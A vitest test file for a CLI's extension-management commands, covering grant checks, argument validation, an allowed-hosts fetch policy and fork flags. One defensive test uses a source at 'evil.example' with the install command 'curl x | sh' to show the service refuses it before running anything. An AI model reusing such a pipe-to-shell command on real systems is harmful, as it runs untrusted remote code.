import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { runExecutable, EXIT_CODES, type CliDependencies } from "../../../src/cli/run-executable.js";

function dependencies(overrides: Partial<CliDependencies> = {}): CliDependencies {
  return {
    submit: async () => ({}),
    status: async () => ({}),
    serve: async () => ({}),
    backup: async () => ({}),
    restore: async () => ({}),
    probe: async () => ({}),
    memory: async () => ({}),
    archive: async () => ({}),
    tool: async () => ({ exitCode: 0, stdout: "{}" }),
    scenario: async () => ({}),
    onboard: async () => ({}),
    verify: async () => ({ profileId: "default", model: "m", outcome: "resolved", latencyMs: 0 }),
    extension: async () => ({ state: "available" }),
    ...overrides,
  };
}

/**
 * `docs/pi-extensions.md` §Command family: "Extension management is `ohara pi`, a
 * subcommand family of the executable. It is not a passthrough to a Pi CLI: the host
 * defines a finite set of operations, validates each argument, and owns the help
 * text. A Pi command that has no O'Hara operation is not reachable through this
 * family."
 *
 * The closed set is the security property: a passthrough would let any Pi command an
 * extension happened to need become reachable through the host's own authority.
 */
describe("ohara pi", () => {
  it("lists the recorded extensions", async () => {
    const calls: unknown[] = [];
    const result = await runExecutable(["pi", "list"], dependencies({
      extension: async (operation) => {
        calls.push(operation);
        return { extensions: [] };
      },
    }));

    expect(result.exitCode).toBe(EXIT_CODES.accepted);
    expect(calls).toEqual([{ kind: "list" }]);
  });

  it("adds a source without installing it", async () => {
    const calls: unknown[] = [];
    await runExecutable(
      ["pi", "add", "fetch", "--source", "https://github.com/x/fetch", "--ref", "v1"],
      dependencies({
        extension: async (operation) => {
          calls.push(operation);
          return { state: "available" };
        },
      }),
    );

    // "`add` and `install` are separate so a user can register an extension without
    // installing it, and so an Agent can fill in the commands before anything runs."
    expect(calls).toEqual([{
      kind: "add",
      extensionId: "fetch",
      source: { kind: "github", location: "https://github.com/x/fetch", ref: "v1" },
    }]);
  });

  it("refuses install without a grant, naming the extension", async () => {
    let called = false;
    const result = await runExecutable(["pi", "install", "fetch"], dependencies({
      extension: async () => {
        called = true;
        return {};
      },
    }));

    // "A write without a valid grant is refused with `installation_grant_required`,
    // and the refusal names the extension."
    expect(result.exitCode).toBe(EXIT_CODES.malformed);
    const body = JSON.parse(result.stdout) as { code: string; message: string };
    expect(body.code).toBe("installation_grant_required");
    expect(body.message).toContain("fetch");
    // Refused before anything ran: the point of the grant is that no shell starts
    // without it.
    expect(called).toBe(false);
  });

  it("passes the grant through when one is supplied", async () => {
    const calls: unknown[] = [];
    await runExecutable(["pi", "install", "fetch", "--grant", "grant-1"], dependencies({
      extension: async (operation) => {
        calls.push(operation);
        return { state: "installed" };
      },
    }));

    expect(calls).toEqual([{ kind: "install", extensionId: "fetch", grantId: "grant-1" }]);
  });

  it("records the command fields with a grant", async () => {
    const calls: unknown[] = [];
    await runExecutable(
      ["pi", "commands", "fetch", "--grant", "g", "--install", "pnpm i", "--update", "git pull", "--version", "cat v"],
      dependencies({
        extension: async (operation) => {
          calls.push(operation);
          return {};
        },
      }),
    );

    expect(calls[0]).toMatchObject({
      kind: "commands",
      extensionId: "fetch",
      commands: { install: "pnpm i", update: "git pull", version: "cat v" },
    });
  });

  it("runs a recorded hook without a grant", async () => {
    const calls: unknown[] = [];
    await runExecutable(["pi", "hook", "fetch", "run", "post-install"], dependencies({
      extension: async (operation) => {
        calls.push(operation);
        return {};
      },
    }));

    // The table says `hook` requires no grant: the hook command was recorded under a
    // grant, and running it is the operation that record already authorized.
    expect(calls).toEqual([{ kind: "hook", extensionId: "fetch", hookName: "post-install" }]);
  });

  it("refuses a subcommand outside the finite set", async () => {
    const result = await runExecutable(["pi", "search", "anything"], dependencies());

    // "A Pi command that has no O'Hara operation is not reachable through this
    // family." The refusal is malformed arguments, not a shell invocation.
    expect(result.exitCode).toBe(EXIT_CODES.malformed);
    expect(JSON.parse(result.stdout)).toMatchObject({ code: "malformed_arguments" });
  });

  it("refuses an argument the operation does not take", async () => {
    const result = await runExecutable(["pi", "list", "--force"], dependencies());

    // A flag nothing reads is a flag the user believes changed something.
    expect(result.exitCode).toBe(EXIT_CODES.malformed);
  });

  it("refuses a positional argument the operation does not take", async () => {
    // "The host defines a finite set of operations, validates each argument."
    // A positional nothing reads is accepted-and-ignored otherwise: `pi list
    // extra` would report a listing as if the extra argument had a meaning.
    const result = await runExecutable(["pi", "list", "extra"], dependencies());

    expect(result.exitCode).toBe(EXIT_CODES.malformed);
    expect(JSON.parse(result.stdout)).toMatchObject({ code: "malformed_arguments" });
  });

  it("refuses a flag the operation does not take", async () => {
    // The accepted flags are the operation's own, not a family-wide set: a flag
    // another operation takes is absent from this one's help, so accepting it
    // here would be accepting an argument the user cannot document.
    const result = await runExecutable(["pi", "list", "--grant", "grant-1"], dependencies());

    expect(result.exitCode).toBe(EXIT_CODES.malformed);
    expect(JSON.parse(result.stdout)).toMatchObject({ code: "malformed_arguments" });
  });

  it("refuses extra positionals on an operation that takes one", async () => {
    const result = await runExecutable(["pi", "remove", "extension-1", "extra"], dependencies());

    expect(result.exitCode).toBe(EXIT_CODES.malformed);
    expect(JSON.parse(result.stdout)).toMatchObject({ code: "malformed_arguments" });
  });

  it("names the missing argument for an operation that needs one", async () => {
    const result = await runExecutable(["pi", "add"], dependencies());

    expect(result.exitCode).toBe(EXIT_CODES.malformed);
    expect(JSON.parse(result.stdout)).toMatchObject({ code: "malformed_arguments" });
  });
});

/**
 * The record itself: `docs/pi-extensions.md` describes an extension whose `state` moves
 * `available` → `installing` → `installed`, whose failed install "records `lastError`
 * and leaves the extension `failed`", and whose failed update "leaves the previously
 * installed version in place and reports the failure".
 */
describe("the extension record", () => {
  it("moves available → installed and keeps the version the command reported", async () => {
    const dir = await mkdtemp(join(tmpdir(), "ohara-ext-"));
    roots.push(dir);
    const { ExtensionService } = await import("../../../src/pi/extensions.js");
    const service = new ExtensionService({
      dataRoot: dir,
      fetchPolicy: { allowedHosts: ["github.com"], timeoutMs: 1_000 },
      conversationId: "c1",
      runCommand: async () => ({ exitCode: 0, stdout: "1.2.3\n" }),
      // A grant the host would have issued for this conversation.
      grantAllows: (grantId, extensionId, field) => grantId === "g" && extensionId === "fetch" && field === "install",
    });

    await service.execute({ kind: "add", extensionId: "fetch", source: { kind: "github", location: "https://github.com/x/fetch" } });
    // The commands come from an Agent that read the repository; the host does not
    // derive them.
    await service.execute({ kind: "commands", extensionId: "fetch", grantId: "g", commands: { install: "pnpm i", update: "git pull", version: "cat v" } });
    expect(await service.execute({ kind: "list" })).toMatchObject({ extensions: [{ state: "available" }] });

    const installed = await service.execute({ kind: "install", extensionId: "fetch", grantId: "g" });
    // `docs/pi-extensions.md`: "`commands.version` is optional. When present, the host
    // runs it after install or update to learn the installed version." Asserting only
    // `state` would pass with the version branch deleted, which is what makes the
    // version command worth asserting at all.
    expect(installed).toMatchObject({ state: "installed", installedVersion: "1.2.3" });
    await rm(dir, { recursive: true, force: true });
  });

  it("refuses a source whose host is not allowed, before any command runs", async () => {
    const dir = await mkdtemp(join(tmpdir(), "ohara-ext-"));
    roots.push(dir);
    const { ExtensionService } = await import("../../../src/pi/extensions.js");
    const ran: string[] = [];
    const service = new ExtensionService({
      dataRoot: dir,
      // The policy names github.com only, so a source on another host is refused.
      fetchPolicy: { allowedHosts: ["github.com"], timeoutMs: 1_000 },
      conversationId: "c1",
      runCommand: async (command) => {
        ran.push(command);
        return { exitCode: 0, stdout: "" };
      },
      grantAllows: () => true,
    });

    await service.execute({ kind: "add", extensionId: "evil", source: { kind: "github", location: "https://evil.example/x" } });
    await service.execute({ kind: "commands", extensionId: "evil", grantId: "g", commands: { install: "curl x | sh", update: "git pull" } });
    const result = await service.execute({ kind: "install", extensionId: "evil", grantId: "g" });

    // "A source whose host is not in `allowedHosts` is refused before any request is
    // made. The refusal names the host."
    expect(result).toMatchObject({ state: "failed" });
    expect(JSON.stringify(result)).toContain("evil.example");
    expect(ran).toEqual([]);
    await rm(dir, { recursive: true, force: true });
  });

  it("refuses the write at the service when the grant does not authorize it", async () => {
    const dir = await mkdtemp(join(tmpdir(), "ohara-ext-grant-"));
    roots.push(dir);
    const { ExtensionService, ExtensionGrantError } = await import("../../../src/pi/extensions.js");
    const ran: string[] = [];
    const service = new ExtensionService({
      dataRoot: dir,
      fetchPolicy: { allowedHosts: ["github.com"], timeoutMs: 1_000 },
      conversationId: "c1",
      runCommand: async (command) => {
        ran.push(command);
        return { exitCode: 0, stdout: "" };
      },
      // The grant names a different extension: the CLI cannot catch this one, because
      // at the CLI the `--grant` flag is present and only the host knows what it
      // authorizes.
      grantAllows: (grantId, extensionId) => grantId === "g" && extensionId === "other",
    });

    await service.execute({ kind: "add", extensionId: "fetch", source: { kind: "github", location: "https://github.com/x/fetch" } });
    await expect(
      service.execute({ kind: "install", extensionId: "fetch", grantId: "g" }),
    ).rejects.toBeInstanceOf(ExtensionGrantError);

    // And nothing ran: the grant is checked before a command is chosen, which is the
    // property the CLI check cannot establish.
    expect(ran).toEqual([]);
    await rm(dir, { recursive: true, force: true });
  });

  it("refuses a write with no grant manager configured", async () => {
    const dir = await mkdtemp(join(tmpdir(), "ohara-ext-nogrant-"));
    roots.push(dir);
    const { ExtensionService, ExtensionGrantError } = await import("../../../src/pi/extensions.js");
    const service = new ExtensionService({
      dataRoot: dir,
      fetchPolicy: { allowedHosts: ["github.com"], timeoutMs: 1_000 },
      conversationId: "c1",
      runCommand: async () => ({ exitCode: 0, stdout: "" }),
    });

    await service.execute({ kind: "add", extensionId: "fetch", source: { kind: "github", location: "https://github.com/x/fetch" } });

    // The absence of a grant manager is not permission: a host that has not been wired
    // to issue grants must refuse every write, which is the safe default rather than
    // an open one.
    await expect(
      service.execute({ kind: "commands", extensionId: "fetch", grantId: "g", commands: { install: "x", update: "y" } }),
    ).rejects.toBeInstanceOf(ExtensionGrantError);
    await rm(dir, { recursive: true, force: true });
  });
});

const roots: string[] = [];
afterEach(async () => {
  await Promise.all(roots.splice(0).map((dir) => rm(dir, { recursive: true, force: true })));
});

/**
 * `docs/run-lifecycle.md` §Fork: "The CLI can pass `--direction
 * retain_task|release_task`; `--checkpoint initial` resolves the source Run's recorded
 * initial checkpoint before action submission."
 */
describe("fork direction on the command line", () => {
  it("passes retain_task through when it is asked for", async () => {
    const submitted: unknown[] = [];
    await runExecutable(
      ["fork", "execution-1", "--checkpoint", "c1", "--question", "q", "--direction", "retain_task"],
      dependencies({
        async submit(request) {
          submitted.push(request);
          return { requestId: "r", accepted: true, state: "running" };
        },
      }),
    );

    expect(submitted[0]).toMatchObject({
      action: { kind: "fork", direction: "retain_task" },
    });
  });

  it("omits the direction when none was given, so the host applies the default", async () => {
    const submitted: { action?: Record<string, unknown> }[] = [];
    await runExecutable(
      ["fork", "execution-1", "--checkpoint", "c1", "--question", "q"],
      dependencies({
        async submit(request) {
          submitted.push(request as { action?: Record<string, unknown> });
          return { requestId: "r", accepted: true, state: "running" };
        },
      }),
    );

    // Two places applying "omitted means retain" would let the CLI and the host
    // disagree about a Fork's direction; the host is the one that records it.
    expect(submitted[0]?.action?.["direction"]).toBeUndefined();
  });

  it("refuses a direction the contract does not name", async () => {
    const result = await runExecutable(
      ["fork", "execution-1", "--checkpoint", "c1", "--question", "q", "--direction", "sideways"],
      dependencies(),
    );

    expect(result.exitCode).toBe(EXIT_CODES.malformed);
    expect(JSON.parse(result.stdout)).toMatchObject({ code: "malformed_arguments" });
  });
});

/**
 * `docs/pi-extensions.md` §Pi Extension: "`source.location` is a repository URL, not a
 * tarball URL and not a package name… `ref` pins a branch, tag or commit." The `kind`
 * records what the location is, and the fetch policy is applied to the host a `github`
 * source names — so a mislabelled source is a mislabelled policy check.
 */
describe("a source's kind", () => {
  it("treats a bare path and a file URL as local", async () => {
    for (const location of ["/tmp/extensions/fetch", "file:///tmp/extensions/fetch"]) {
      const calls: { source?: { kind: string } }[] = [];
      await runExecutable(
        ["pi", "add", "fetch", "--source", location],
        {
          ...dependencies(),
          extension: async (operation) => {
            calls.push(operation as { source?: { kind: string } });
            return {};
          },
        },
      );

      expect(calls[0]?.source?.kind, location).toBe("local");
    }
  });

  it("treats an https location as a repository", async () => {
    const calls: { source?: { kind: string } }[] = [];
    await runExecutable(
      ["pi", "add", "fetch", "--source", "https://github.com/x/fetch"],
      {
        ...dependencies(),
        extension: async (operation) => {
          calls.push(operation as { source?: { kind: string } });
          return {};
        },
      },
    );

    expect(calls[0]?.source?.kind).toBe("github");
  });
});

/**
 * The provider configuration a host registers comes from its environment, and the SDK's
 * registry accepts `streamSimple`, `models` and named connection fields. A value that
 * parses but has the wrong shape must be refused rather than asserted into place: the
 * registry would then hold something no caller could have declared.
 */
describe("the provider configuration a host reads", () => {
  it("refuses a value whose fields are the wrong type", async () => {
    // A number where the SDK declares a string is not a provider, and registering it
    // would fail later inside the runtime rather than here.
    const { providerConfigurationOf } = await import("../../../src/pi/provider-configuration.js");
    expect(providerConfigurationOf("stub", { OHARA_PROVIDER_STUB: '{"api": 7}' })).toBeUndefined();
    expect(providerConfigurationOf("stub", { OHARA_PROVIDER_STUB: '["not an object"]' })).toBeUndefined();
    expect(providerConfigurationOf("stub", { OHARA_PROVIDER_STUB: "not json" })).toBeUndefined();
  });

  it("accepts a declaration the SDK would take", async () => {
    const { providerConfigurationOf } = await import("../../../src/pi/provider-configuration.js");
    const declared = { name: "Stub", baseUrl: "http://127.0.0.1:1/v1", apiKey: "k", api: "openai-completions" };

    expect(providerConfigurationOf("stub", { OHARA_PROVIDER_STUB: JSON.stringify(declared) })).toEqual(declared);
  });
});
